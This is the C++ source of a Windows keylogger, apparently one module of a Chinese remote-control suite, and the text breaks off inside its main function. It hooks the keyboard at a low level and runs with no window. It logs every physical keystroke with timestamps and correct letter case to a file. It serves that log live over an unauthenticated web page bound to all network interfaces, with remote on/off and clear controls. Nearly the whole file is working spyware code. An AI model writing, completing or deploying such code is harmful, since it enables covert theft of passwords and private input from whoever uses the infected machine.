// ===========================================================================
// BaiqinKeyboardLogger.cpp
// 柏钦远控 - 键盘记录服务 (独立 exe, 纯后台)
// ---------------------------------------------------------------------------
// 功能:
//   1. 通过 WH_KEYBOARD_LL 低级键盘钩子实时记录物理键盘按过的按键名
//      (过滤注入事件 LLKHF_INJECTED, 仅记录真实物理按键)
//   2. 按键记录实时追加保存到 exe 同目录 "BaiqinKeyboardLogger.txt"
//      (每行格式: [YYYY-MM-DD HH:MM:SS] 按键名, UTF-8 编码)
//   3. 开放独立 HTTP Web 端口 (默认 7287, 可由 baiqin_config.ini 配置):
//      - GET /     : 键盘记录查看网站 (顶部含"返回主控"按钮)
//      - GET /keys : 实时返回 BaiqinKeyboardLogger.txt 全部内容 (text/plain)
//        网站前端通过 fetch 轮询 /keys 动态渲染, 页面不刷新
//   4. 配置来源: 与主服务共用 exe 同目录 "baiqin_config.ini"
//      - [baiqin] KeyboardLoggerPort : 本服务端口 (默认 7287)
//      - [baiqin] Port               : 主远控端口 ("返回主控"按钮跳转, 默认 7281)
//   5. 字母大小写感知 (2026-11 新增):
//      - 字母键 (A-Z) 依据按下瞬间的实际 Shift / CapsLock 状态输出大小写:
//        无 Shift 且 CapsLock 关 -> 记录小写 (a-z)
//        按下 Shift 或 CapsLock 开启 (二者互斥) -> 记录大写 (A-Z)
//      - CapsLock 初始状态自线程消息队列创建后读取, 之后由钩子自维护翻转
//   6. 记录开关 + 一键清空 (网站页面上操作, 状态持久化):
//      - 顶部开关: 开启=记录键盘按键, 关闭=不记录任何按键
//        状态写入 baiqin_config.ini [baiqin] KeyLogEnabled (兼容 [Server] 段)
//      - 🚫 按钮: 清空 BaiqinKeyboardLogger.txt 全部文字记录 (文件保留不删除)
//   7. 极度依赖主服务 LANRemoteControlWebService.exe:
//      - 启动时检测主服务, 未运行则静默退出
//      - 运行期间每约 4 秒复查一次, 主服务退出则本服务优雅退出
// 开发环境: VS2022 x64 Release, 纯 Win32, 无 MFC/Qt
// 字符集: Unicode / 源码 UTF-8(带BOM) / 子系统 Windows (无窗口)
// ===========================================================================

#include <winsock2.h>    // Winsock2 核心 (须在 windows.h 之前包含)
#include <ws2tcpip.h>    // inet_pton 等
#include <windows.h>     // Windows API 核心 (含键盘钩子)
#include <shlwapi.h>     // PathRemoveFileSpecW / PathFindFileNameW
#include <tlhelp32.h>    // CreateToolhelp32Snapshot (检测主服务)

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cctype>
#include <cstdint>
#include <string>
#include <sstream>
#include <vector>

// ---------------------------------------------------------------------------
// 链接依赖库
// ---------------------------------------------------------------------------
#pragma comment(lib, "ws2_32.lib")    // Winsock2
#pragma comment(lib, "shlwapi.lib")   // Shell 轻量工具
#pragma comment(lib, "user32.lib")    // 键盘钩子 SetWindowsHookExW

// 强制 Windows 子系统 + wWinMain 入口点 (即使项目误设为 Console 也不报 LNK2001)
#pragma comment(linker, "/SUBSYSTEM:WINDOWS /ENTRY:wWinMainCRTStartup")

// ===========================================================================
// 全局配置与常量
// ===========================================================================

static const wchar_t* INI_FILENAME   = L"baiqin_config.ini";
static const wchar_t* LOG_FILENAME   = L"BaiqinKeyboardLogger.txt";
static const wchar_t* MAIN_EXE_NAME  = L"LANRemoteControlWebService.exe";
static const wchar_t* g_baiqinMutexName =
    L"Global\\baiqin_BaiqinKeyboardLogger_SingleInstance";

static const size_t MAX_HTTP_REQ_SIZE = 64 * 1024;   // 最大 HTTP 请求 (防御)
static const size_t MAX_LOG_READ_SIZE = 4 * 1024 * 1024; // /keys 最多回传 4MB

struct Config {
    wchar_t bindIP[64];      // 监听 IP
    int     listenPort;      // 键盘记录网站端口 (默认 7287)
    int     mainPort;        // 主远控端口 (返回主控按钮跳转, 默认 7281)
};
static Config g_cfg;

static std::wstring g_logPath;            // BaiqinKeyboardLogger.txt 完整路径
static volatile LONG g_hookRunning = 0;   // 钩子线程存活标记
static volatile LONG g_logEnabled = 1;    // 记录开关: 1=记录按键, 0=不记录 (网站可切换, ini 持久化)
static volatile LONG g_capsOn = 0;        // CapsLock 大写锁定状态 (钩子内自维护翻转)

// baiqin 专属互斥锁 (防重复启动)
static bool CheckSingleInstance() {
    HANDLE hMutex = CreateMutexW(nullptr, TRUE, g_baiqinMutexName);
    if (hMutex == nullptr) return false;
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        CloseHandle(hMutex);
        return false;
    }
    // 句柄保持打开, 进程退出时操作系统自动释放
    return true;
}

// ===========================================================================
// 编码转换
// ===========================================================================

static std::wstring Utf8ToWide(const std::string& utf8) {
    if (utf8.empty()) return L"";
    int len = MultiByteToWideChar(CP_UTF8, 0, utf8.c_str(),
        (int)utf8.size(), nullptr, 0);
    if (len <= 0) return L"";
    std::wstring w((size_t)len, 0);
    MultiByteToWideChar(CP_UTF8, 0, utf8.c_str(),
        (int)utf8.size(), &w[0], len);
    return w;
}

static std::string WideToUtf8(const std::wstring& wide) {
    if (wide.empty()) return "";
    int len = WideCharToMultiByte(CP_UTF8, 0, wide.c_str(),
        (int)wide.size(), nullptr, 0, nullptr, nullptr);
    if (len <= 0) return "";
    std::string s((size_t)len, 0);
    WideCharToMultiByte(CP_UTF8, 0, wide.c_str(),
        (int)wide.size(), &s[0], len, nullptr, nullptr);
    return s;
}

// ===========================================================================
// 工具函数
// ===========================================================================

// exe 所在目录 (含末尾反斜杠)
static std::wstring GetExeDir() {
    wchar_t buf[MAX_PATH] = {0};
    GetModuleFileNameW(nullptr, buf, MAX_PATH);
    PathRemoveFileSpecW(buf);
    std::wstring d = buf;
    if (!d.empty() && d.back() != L'\\') d += L'\\';
    return d;
}

static std::wstring GetIniPath() {
    return GetExeDir() + INI_FILENAME;
}

// ===========================================================================
// ini 手动解析 (UTF-8 / UTF-16 LE BOM 均兼容, 与主服务写入格式一致)
// ===========================================================================

static std::string ReadFileUtf8(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return "";
    DWORD size = GetFileSize(h, nullptr);
    if (size == INVALID_FILE_SIZE || size == 0) { CloseHandle(h); return ""; }
    std::string data(size, 0);
    DWORD rd = 0;
    BOOL ok = ReadFile(h, &data[0], size, &rd, nullptr);
    CloseHandle(h);
    if (!ok) return "";
    data.resize(rd);
    // 去掉 UTF-8 BOM / UTF-16 LE BOM (主服务可能写入 UTF-16 LE ini)
    if (data.size() >= 2 &&
        (unsigned char)data[0] == 0xFF && (unsigned char)data[1] == 0xFE) {
        // UTF-16 LE -> 转 UTF-8
        std::wstring w;
        w.resize(data.size() / 2);
        for (size_t i = 0; i < w.size(); ++i) {
            unsigned char b0 = (unsigned char)data[i * 2];
            unsigned char b1 = (unsigned char)data[i * 2 + 1];
            w[i] = (wchar_t)(b0 | (b1 << 8));
        }
        return WideToUtf8(w);
    }
    if (data.size() >= 3 && (unsigned char)data[0] == 0xEF &&
        (unsigned char)data[1] == 0xBB && (unsigned char)data[2] == 0xBF) {
        data.erase(0, 3);
    }
    return data;
}

// 解析 ini 文本中 section.key 的值 (手动解析, 大小写不敏感)
static std::wstring IniGetWide(const std::string& iniRaw,
        const std::wstring& section, const std::wstring& key,
        const std::wstring& def) {
    std::wstring all = Utf8ToWide(iniRaw);
    for (size_t i = 0; i < all.size(); ++i) {
        if (all[i] == L'\r') all[i] = L'\n';
    }
    size_t pos = 0;
    while (pos < all.size()) {
        size_t nl = all.find(L'\n', pos);
        if (nl == std::wstring::npos) nl = all.size();
        std::wstring line = all.substr(pos, nl - pos);
        size_t a = line.find_first_not_of(L" \t");
        if (a != std::wstring::npos) {
            size_t b = line.find_last_not_of(L" \t");
            line = line.substr(a, b - a + 1);
        } else {
            line.clear();
        }

        if (!line.empty() && line[0] == L'[') {
            size_t rb = line.find(L']');
            if (rb != std::wstring::npos) {
                std::wstring sec = line.substr(1, rb - 1);
                if (_wcsicmp(sec.c_str(), section.c_str()) == 0) {
                    // 进入目标 section, 逐行找 key 直到下一个 [
                    size_t p2 = nl + 1;
                    while (p2 < all.size()) {
                        size_t nl2 = all.find(L'\n', p2);
                        if (nl2 == std::wstring::npos) nl2 = all.size();
                        std::wstring l2 = all.substr(p2, nl2 - p2);
                        size_t a2 = l2.find_first_not_of(L" \t");
                        if (a2 != std::wstring::npos) {
                            size_t b2 = l2.find_last_not_of(L" \t");
                            l2 = l2.substr(a2, b2 - a2 + 1);
                        } else {
                            l2.clear();
                        }
                        if (!l2.empty() && l2[0] == L'[') break;
                        size_t eq = l2.find(L'=');
                        if (eq != std::wstring::npos) {
                            std::wstring k = l2.substr(0, eq);
                            std::wstring v = l2.substr(eq + 1);
                            size_t ka = k.find_first_not_of(L" \t");
                            if (ka != std::wstring::npos) {
                                size_t kb = k.find_last_not_of(L" \t");
                                k = k.substr(ka, kb - ka + 1);
                            }
                            if (_wcsicmp(k.c_str(), key.c_str()) == 0) {
                                size_t va = v.find_first_not_of(L" \t");
                                if (va != std::wstring::npos) {
                                    size_t vb = v.find_last_not_of(L" \t");
                                    v = v.substr(va, vb - va + 1);
                                }
                                return v;
                            }
                        }
                        p2 = nl2 + 1;
                    }
                }
            }
        }
        pos = nl + 1;
    }
    return def;
}

static int IniGetInt(const std::string& iniRaw,
        const std::wstring& section, const std::wstring& key, int def) {
    std::wstring v = IniGetWide(iniRaw, section, key, L"");
    if (v.empty()) return def;
    return (int)wcstol(v.c_str(), nullptr, 10);
}

// 先读 [baiqin] 再兼容 [Server] 段 (与主服务双段写入习惯一致)
static int IniGetIntCompat(const std::string& iniRaw,
        const std::wstring& key, int def) {
    int v = IniGetInt(iniRaw, L"baiqin", key, def);
    if (v == def) {
        v = IniGetInt(iniRaw, L"Server", key, def);
    }
    return v;
}

// 加载配置 (ini 缺失时使用默认值, 不主动创建配置文件)
static void LoadConfig() {
    // 使用安全版 wcsncpy_s(_TRUNCATE 自动保证 \0 结尾), 避免 MSVC C4996(SDL检查下为错误)
    wcsncpy_s(g_cfg.bindIP, L"0.0.0.0", _TRUNCATE);
    g_cfg.listenPort = 7287;
    g_cfg.mainPort   = 7281;

    std::string iniRaw = ReadFileUtf8(GetIniPath());
    if (iniRaw.empty()) return;

    std::wstring ip = IniGetWide(iniRaw, L"baiqin", L"IP", L"");
    if (ip.empty()) ip = IniGetWide(iniRaw, L"Server", L"IP", L"");
    if (!ip.empty()) {
        wcsncpy_s(g_cfg.bindIP, ip.c_str(), _TRUNCATE);
    }

    g_cfg.listenPort = IniGetIntCompat(iniRaw, L"KeyboardLoggerPort", 7287);
    g_cfg.mainPort   = IniGetIntCompat(iniRaw, L"Port", 7281);

    if (g_cfg.listenPort <= 0 || g_cfg.listenPort > 65535) g_cfg.listenPort = 7287;
    if (g_cfg.mainPort   <= 0 || g_cfg.mainPort   > 65535) g_cfg.mainPort   = 7281;

    // 记录开关 (1=记录 0=不记录), 缺省视为开启
    g_logEnabled = (IniGetIntCompat(iniRaw, L"KeyLogEnabled", 1) != 0) ? 1 : 0;
}

// 持久化记录开关到 baiqin_config.ini ([baiqin] 与 [Server] 双段写入, 与主服务习惯一致)
static void SaveLogEnabled(int enabled) {
    const std::wstring ini = GetIniPath();
    const wchar_t* v = enabled ? L"1" : L"0";
    WritePrivateProfileStringW(L"baiqin", L"KeyLogEnabled", v, ini.c_str());
    WritePrivateProfileStringW(L"Server", L"KeyLogEnabled", v, ini.c_str());
}

// ===========================================================================
// 主服务依赖检测 (与 LANFileShareSvc / LANRemoteWallpaperServer / 
// BaiqinProcessManagement 保持同一策略)
// ===========================================================================

static bool IsMainServiceRunning() {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return true; // 查询失败时不误退
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    bool found = false;
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, MAIN_EXE_NAME) == 0) {
                found = true;
                break;
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return found;
}

// ===========================================================================
// 键盘记录核心: WH_KEYBOARD_LL 低级钩子 + 实时追加写入
// ===========================================================================

// 追加一行按键记录到 BaiqinKeyboardLogger.txt (UTF-8, 每次写入即关闭)
static void AppendKeyRecord(const std::wstring& keyName) {
    if (keyName.empty()) return;

    // 时间戳
    SYSTEMTIME st;
    GetLocalTime(&st);
    wchar_t ts[64] = {0};
    swprintf(ts, 64, L"[%04d-%02d-%02d %02d:%02d:%02d] ",
             st.wYear, st.wMonth, st.wDay,
             st.wHour, st.wMinute, st.wSecond);

    std::string lineUtf8 = WideToUtf8(std::wstring(ts) + keyName + L"\r\n");
    if (lineUtf8.empty()) return;

    HANDLE h = CreateFileW(g_logPath.c_str(), GENERIC_WRITE,
        FILE_SHARE_READ, nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;

    // 新文件写入 UTF-8 BOM
    DWORD size = GetFileSize(h, nullptr);
    if (size == 0) {
        unsigned char bom[3] = {0xEF, 0xBB, 0xBF};
        DWORD wr = 0;
        WriteFile(h, bom, 3, &wr, nullptr);
    }
    SetFilePointer(h, 0, nullptr, FILE_END);
    DWORD wr = 0;
    WriteFile(h, lineUtf8.data(), (DWORD)lineUtf8.size(), &wr, nullptr);
    FlushFileBuffers(h);
    CloseHandle(h);
}

// VK -> 按键名: 优先 GetKeyNameTextW (系统本地化名称), 失败则回退 VK 编码
// 字母键 (A-Z) 例外: 按按下瞬间的 Shift / CapsLock 实际状态输出大小写
static std::wstring GetKeyName(const KBDLLHOOKSTRUCT* k) {
    wchar_t buf[64] = {0};

    // ---- 字母键大小写判断 ----
    // 大写条件 = Shift 按下 与 CapsLock 开启 的异或 (标准键盘行为):
    //   仅 Shift 按下      -> 大写
    //   仅 CapsLock 开启   -> 大写
    //   同时按下/开启      -> 小写 (Shift 抵消 CapsLock)
    //   都没有             -> 小写
    if (k->vkCode >= 0x41 && k->vkCode <= 0x5A) {
        bool shiftDown = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
        bool capsOn    = (g_capsOn != 0);
        bool upper     = (shiftDown != capsOn);
        wchar_t letter = (wchar_t)((k->vkCode - 0x41) + (upper ? 0x41 : 0x61));
        return std::wstring(1, letter);
    }

    // 组装 GetKeyNameTextW 所需 lParam: 扫描码<<16, 扩展键 bit24
    LONG lp = (LONG)((k->scanCode & 0xFF) << 16);
    if (k->flags & LLKHF_EXTENDED) lp |= (1 << 24);

    int n = GetKeyNameTextW(lp, buf, 64);
    if (n > 0) {
        buf[63] = L'\0';
        std::wstring name(buf, (size_t)n);
        // 去除可能的 "右 Shift"/空格类前后空白
        size_t a = name.find_first_not_of(L" \t");
        if (a != std::wstring::npos) {
            size_t b = name.find_last_not_of(L" \t");
            return name.substr(a, b - a + 1);
        }
        return L"";
    }

    // 回退: 显示 VK 编码, 保证任何按键都有记录
    wchar_t fb[32] = {0};
    swprintf(fb, 32, L"VK:0x%02X", (unsigned)k->vkCode);
    return fb;
}

// 低级键盘钩子回调 (运行在钩子线程, 仅记录 keydown, 过滤注入事件)
static LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION &&
        (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        const KBDLLHOOKSTRUCT* k = (const KBDLLHOOKSTRUCT*)lParam;
        if (k && !(k->flags & LLKHF_INJECTED)) {   // 仅记录物理按键
            if (k->vkCode == VK_CAPITAL) {         // CapsLock: 翻转自维护的大写锁定状态
                g_capsOn = g_capsOn ? 0 : 1;
            }
            if (g_logEnabled) {                    // 记录开关: 关闭时不记录任何按键
                AppendKeyRecord(GetKeyName(k));
            }
        }
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

// 钩子线程: 安装低级钩子 + 消息泵 (钩子回调必须依赖消息循环)
static DWORD WINAPI KeyboardHookThread(LPVOID) {
    // 强制创建线程消息队列后读取 CapsLock 初始状态
    // (GetKeyState 的翻转位依赖线程消息队列, 队列创建时会从系统全局状态同步)
    MSG qinit;
    PeekMessageW(&qinit, nullptr, WM_NULL, WM_NULL, PM_NOREMOVE);
    g_capsOn = (GetKeyState(VK_CAPITAL) & 0x0001) ? 1 : 0;

    HHOOK hHook = SetWindowsHookExW(WH_KEYBOARD_LL,
        LowLevelKeyboardProc, GetModuleHandleW(nullptr), 0);
    if (!hHook) {
        InterlockedExchange(&g_hookRunning, 0);
        return 1;
    }
    InterlockedExchange(&g_hookRunning, 1);

    MSG msg;
    // GetMessageW 返回 0 (WM_QUIT) 或 -1 (错误) 时退出循环
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    UnhookWindowsHookEx(hHook);
    InterlockedExchange(&g_hookRunning, 0);
    return 0;
}

// ===========================================================================
// HTTP 工具
// ===========================================================================

static size_t CaseInsensitiveFind(const std::string& haystack, const std::string& needle) {
    std::string h = haystack, n = needle;
    for (size_t i = 0; i < h.size(); ++i)
        h[i] = (char)toupper((unsigned char)h[i]);
    for (size_t i = 0; i < n.size(); ++i)
        n[i] = (char)toupper((unsigned char)n[i]);
    return h.find(n);
}

static bool TcpSendAll(SOCKET sock, const char* data, int len) {
    int totalSent = 0;
    while (totalSent < len) {
        int sent = send(sock, data + totalSent, len - totalSent, 0);
        if (sent == SOCKET_ERROR) return false;
        totalSent += sent;
    }
    return true;
}

// 构建响应 (宽字符串 body -> UTF-8)
static std::string BuildHttpResponse(const std::wstring& body,
        const char* statusLine = "200 OK",
        const char* contentType = "text/html; charset=utf-8") {
    std::string bodyUtf8 = WideToUtf8(body);
    std::ostringstream resp;
    resp << "HTTP/1.1 " << statusLine << "\r\n"
         << "Content-Type: " << contentType << "\r\n"
         << "Content-Length: " << bodyUtf8.size() << "\r\n"
         << "Cache-Control: no-store\r\n"
         << "Connection: close\r\n"
         << "\r\n"
         << bodyUtf8;
    return resp.str();
}

// 构建响应 (原始字节 body, 用于 /keys 回传日志内容)
static std::string BuildRawResponse(const std::string& body, const char* contentType) {
    std::ostringstream resp;
    resp << "HTTP/1.1 200 OK\r\n"
         << "Content-Type: " << contentType << "\r\n"
         << "Content-Length: " << body.size() << "\r\n"
         << "Cache-Control: no-store\r\n"
         << "Connection: close\r\n"
         << "\r\n"
         << body;
    return resp.str();
}

// 读取按键记录文件全部内容 (共享写打开, 最多 4MB, 不锁死正在写入的钩子)
static std::string ReadKeyLog() {
    HANDLE h = CreateFileW(g_logPath.c_str(), GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return "";
    DWORD size = GetFileSize(h, nullptr);
    if (size == INVALID_FILE_SIZE || size == 0) { CloseHandle(h); return ""; }
    if (size > MAX_LOG_READ_SIZE) size = (DWORD)MAX_LOG_READ_SIZE;
    std::string data((size_t)size, 0);
    DWORD rd = 0;
    ReadFile(h, &data[0], size, &rd, nullptr);
    CloseHandle(h);
    data.resize(rd);
    return data;
}

// 清空按键记录: 将 BaiqinKeyboardLogger.txt 内容截断为 0 字节 (文件保留, 不删除)
// 依赖打开时的 FILE_SHARE_WRITE 共享: 即使钩子正在写入也不会失败, 最多多留一条竞争记录
static bool ClearKeyLog() {
    HANDLE h = CreateFileW(g_logPath.c_str(), GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
        OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    SetFilePointer(h, 0, nullptr, FILE_BEGIN);
    BOOL ok = SetEndOfFile(h);
    CloseHandle(h);
    return ok != FALSE;
}

// ===========================================================================
// HTML 页面: 键盘记录查看站 (fetch 轮询动态渲染, 页面不刷新)
// ===========================================================================

static std::string GetIndexPage() {
    std::wostringstream html;
    html
    << L"<!DOCTYPE html>\n"
    << L"<html lang=\"zh\">\n"
    << L"<head>\n"
    << L"<meta charset=\"UTF-8\">\n"
    << L"<meta name=\"viewport\" content=\"width=device-width,initial-scale=1,viewport-fit=cover\">\n"
    << L"<title>BaiqinKeyboardLogger · 键盘记录</title>\n"
    << L"<script>var MAIN_PORT=" << g_cfg.mainPort << L";</script>\n"
    << L"<style>\n"
    << L"  *{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}\n"
    << L"  html,body{background:#0f1115;color:#e8e8e8;font-family:system-ui,-apple-system,'Segoe UI','Microsoft YaHei',sans-serif;min-height:100vh}\n"
    << L"  .topbar{display:flex;align-items:center;gap:10px;padding:12px 14px;background:#1a1d24;border-bottom:1px solid #2a2f3a;padding-top:calc(12px + env(safe-area-inset-top,0px))}\n"
    << L"  .back{display:flex;align-items:center;gap:6px;padding:8px 14px;border:none;border-radius:20px;background:#0a84ff;color:#fff;font-size:15px;cursor:pointer}\n"
    << L"  .back:active{transform:scale(0.96)}\n"
    << L"  .title{font-size:17px;font-weight:600;color:#fff}\n"
    << L"  .status{margin-left:auto;font-size:12px;color:#8fd3ff}\n"
    << L"  .wrap{padding:14px}\n"
    << L"  .ctrlbar{display:flex;align-items:center;gap:10px;margin-bottom:10px}\n"
    << L"  .switch{position:relative;display:inline-block;width:46px;height:26px;flex:none}\n"
    << L"  .switch input{opacity:0;width:0;height:0}\n"
    << L"  .slider{position:absolute;cursor:pointer;inset:0;background:#555;border-radius:26px;transition:.2s}\n"
    << L"  .slider:before{content:\"\";position:absolute;height:20px;width:20px;left:3px;top:3px;background:#fff;border-radius:50%;transition:.2s}\n"
    << L"  input:checked+.slider{background:#34c759}\n"
    << L"  input:checked+.slider:before{transform:translateX(20px)}\n"
    << L"  .swlabel{font-size:13px;color:#8fd3ff}\n"
    << L"  .clearbtn{margin-left:auto;background:#3a1f22;border:1px solid #5a3035;color:#ff6b6b;"
          L"border-radius:10px;font-size:18px;padding:5px 16px;cursor:pointer}\n"
    << L"  .clearbtn:active{transform:scale(0.95)}\n"
    << L"  pre{background:#161a22;border:1px solid #2a2f3a;border-radius:10px;padding:12px;"
          L"font-family:Consolas,monospace;font-size:13px;line-height:1.6;"
          L"white-space:pre-wrap;word-break:break-all;max-height:calc(100vh - 210px);overflow:auto;margin:0}\n"
    << L"  .empty{color:#777}\n"
    << L"</style>\n"
    << L"</head>\n"
    << L"<body>\n"
    << L"<div class=\"topbar\">\n"
    << L"  <button class=\"back\" onclick=\"backMain()\">\n"
    << L"    <svg viewBox=\"0 0 24 24\" width=\"16\" height=\"16\" fill=\"#fff\"><path d=\"M15.4 7.4L14 6l-6 6 6 6 1.4-1.4L10.8 12z\"/></svg>\n"
    << L"    返回主控\n"
    << L"  </button>\n"
    << L"  <span class=\"title\">👁 键盘记录</span>\n"
    << L"  <span class=\"status\" id=\"st\">同步中...</span>\n"
    << L"</div>\n"
    << L"<div class=\"wrap\">\n"
    << L"  <div class=\"ctrlbar\">\n"
    << L"    <label class=\"switch\"><input type=\"checkbox\" id=\"tg\"><span class=\"slider\"></span></label>\n"
    << L"    <span class=\"swlabel\" id=\"swlabel\">记录: ...</span>\n"
    << L"    <button class=\"clearbtn\" onclick=\"clearLog()\" title=\"清空所有记录(文件保留)\">🚫</button>\n"
    << L"  </div>\n"
    << L"  <pre id=\"log\"><span class=\"empty\">加载中...</span></pre>\n"
    << L"</div>\n"
    << L"<script>\n"
    // 返回主控: 跳转到主远控网站 (端口由 baiqin_config.ini [baiqin] Port 配置)
    << L"function backMain(){window.location.href='http://'+location.hostname+':'+(MAIN_PORT)+'/';}\n"
    << L"var pre=document.getElementById('log');\n"
    << L"var st=document.getElementById('st');\n"
    << L"var tg=document.getElementById('tg');\n"
    << L"var swlabel=document.getElementById('swlabel');\n"
    << L"var lastText=null;\n"
    << L"var enabledNow=true;\n"
    << L"var tick=0;\n"
    << L"function applyState(on){\n"
    << L"  enabledNow=!!on;\n"
    << L"  tg.checked=enabledNow;\n"
    << L"  swlabel.textContent=enabledNow?'记录: 开启':'记录: 关闭';\n"
    << L"  swlabel.style.color=enabledNow?'#8fd3ff':'#ff6b6b';\n"
    << L"}\n"
    << L"fetch('/api/status',{cache:'no-store'}).then(function(r){return r.text();})\n"
    << L"  .then(function(s){applyState(s.trim()==='1');}).catch(function(){});\n"
    << L"tg.addEventListener('change',function(){\n"
    << L"  var on=tg.checked?1:0;\n"
    << L"  fetch('/api/enable?on='+on,{cache:'no-store'}).then(function(r){return r.text();})\n"
    << L"    .then(function(s){applyState(s.trim()==='1');});\n"
    << L"});\n"
    << L"function clearLog(){\n"
    << L"  if(!confirm('确定清空所有键盘记录吗?\\n(仅清空文字内容, BaiqinKeyboardLogger.txt 文件保留)'))return;\n"
    << L"  fetch('/api/clear',{cache:'no-store'}).then(function(){lastText=null;refresh();});\n"
    << L"}\n"
    << L"function autoScroll(){pre.scrollTop=pre.scrollHeight;}\n"
    << L"function refresh(){\n"
    << L"  fetch('/keys',{cache:'no-store'}).then(function(r){\n"
    << L"    if(!r.ok)throw 0;return r.text();\n"
    << L"  }).then(function(s){\n"
    << L"    if(s!==lastText){\n"
    << L"      var atBottom=(pre.scrollHeight-pre.scrollTop-pre.clientHeight<40);\n"
    << L"      lastText=s;\n"
    << L"      if(!s){pre.innerHTML='<span class=\"empty\">'+(enabledNow?'(暂无按键记录, 按下物理键盘任意键后此处实时显示)':'(记录已关闭, 打开上方开关后恢复记录)')+'</span>';}\n"
    << L"      else{pre.textContent=s; if(atBottom)autoScroll();}\n"
    << L"    }\n"
    << L"    st.textContent='实时同步中';\n"
    << L"    if((tick++%5)===0){\n"
    << L"      fetch('/api/status',{cache:'no-store'}).then(function(r){return r.text();})\n"
    << L"        .then(function(s2){applyState(s2.trim()==='1');}).catch(function(){});\n"
    << L"    }\n"
    << L"  }).catch(function(){st.textContent='同步失败, 重试中...';});\n"
    << L"}\n"
    << L"refresh();\n"
    << L"setInterval(refresh,1000);\n"
    << L"</script>\n"
    << L"</body>\n"
    << L"</html>\n";
    return BuildHttpResponse(html.str());
}

static std::string GetNotFoundPage() {
    std::wostringstream html;
    html
    << L"<!DOCTYPE html>\n"
    << L"<html lang=\"zh\">\n"
    << L"<head><meta charset=\"UTF-8\"><title>404</title></head>\n"
    << L"<body style=\"background:#0f1115;color:#e8e8e8;font-family:system-ui;text-align:center;padding-top:60px\">"
    << L"<h2>404 Not Found</h2><a href=\"/\" style=\"color:#8fd3ff\">返回首页</a></body>\n"
    << L"</html>\n";
    return BuildHttpResponse(html.str(), "404 Not Found");
}

// ===========================================================================
// HTTP 请求处理
// ===========================================================================

static std::string HandleRequest(const std::string& request) {
    size_t methodEnd = request.find(' ');
    if (methodEnd == std::string::npos) return GetNotFoundPage();
    std::string method = request.substr(0, methodEnd);

    size_t pathEnd = request.find(' ', methodEnd + 1);
    if (pathEnd == std::string::npos) return GetNotFoundPage();
    std::string path = request.substr(methodEnd + 1, pathEnd - methodEnd - 1);

    // 捕获查询串 (供 /api/enable 使用)
    std::string query;
    size_t qpos = path.find('?');
    if (qpos != std::string::npos) {
        query = path.substr(qpos + 1);
        path = path.substr(0, qpos);
    }

    // ---- GET / : 键盘记录查看站 ----
    if (method == "GET" && (path == "/" || path == "/index.html")) {
        return GetIndexPage();
    }

    // ---- GET /keys : 实时返回按键记录文件内容 (前端轮询此接口) ----
    if (method == "GET" && path == "/keys") {
        return BuildRawResponse(ReadKeyLog(), "text/plain; charset=utf-8");
    }

    // ---- GET /api/status : 返回记录开关状态 ("1"=开启 "0"=关闭) ----
    if (method == "GET" && path == "/api/status") {
        return BuildRawResponse(g_logEnabled ? "1" : "0", "text/plain; charset=utf-8");
    }

    // ---- GET /api/enable?on=1/0 : 设置记录开关并持久化到 baiqin_config.ini ----
    if (method == "GET" && path == "/api/enable") {
        int on = (query.find("on=1") != std::string::npos) ? 1 : 0;
        g_logEnabled = on;
        SaveLogEnabled(on);
        return BuildRawResponse(g_logEnabled ? "1" : "0", "text/plain; charset=utf-8");
    }

    // ---- GET /api/clear : 清空按键记录 (txt 文件保留, 内容截断为 0 字节) ----
    if (method == "GET" && path == "/api/clear") {
        bool ok = ClearKeyLog();
        return BuildRawResponse(ok ? "ok" : "fail", "text/plain; charset=utf-8");
    }

    // ---- GET /favicon.ico : 空响应, 避免噪音 ----
    if (method == "GET" && path == "/favicon.ico") {
        return "HTTP/1.1 204 No Content\r\n"
               "Content-Length: 0\r\n"
               "Connection: close\r\n"
               "\r\n";
    }

    return GetNotFoundPage();
}

// ===========================================================================
// 主函数 (Windows 子系统, 纯后台无窗口)
// ===========================================================================

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    // ---- 防重复启动 (内核互斥锁) ----
    if (!CheckSingleInstance()) {
        return 0;   // 已有实例在运行, 静默退出
    }

    // ---- 极度依赖主服务: 未运行则静默退出 (双击直接启动同样生效) ----
    if (!IsMainServiceRunning()) {
        return 0;
    }

    // ---- 加载配置 (baiqin_config.ini) ----
    LoadConfig();
    g_logPath = GetExeDir() + LOG_FILENAME;

    // ---- 启动键盘钩子线程 (记录物理按键 -> BaiqinKeyboardLogger.txt) ----
    // 句柄保留至进程退出时统一等待并关闭 (供清理阶段 PostThreadMessage 使用)
    HANDLE hHookThread = CreateThread(nullptr, 0, KeyboardHookThread, nullptr, 0, nullptr);

    // ---- 初始化 Winsock ----
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return 1;
    }

    // ---- 创建监听 socket ----
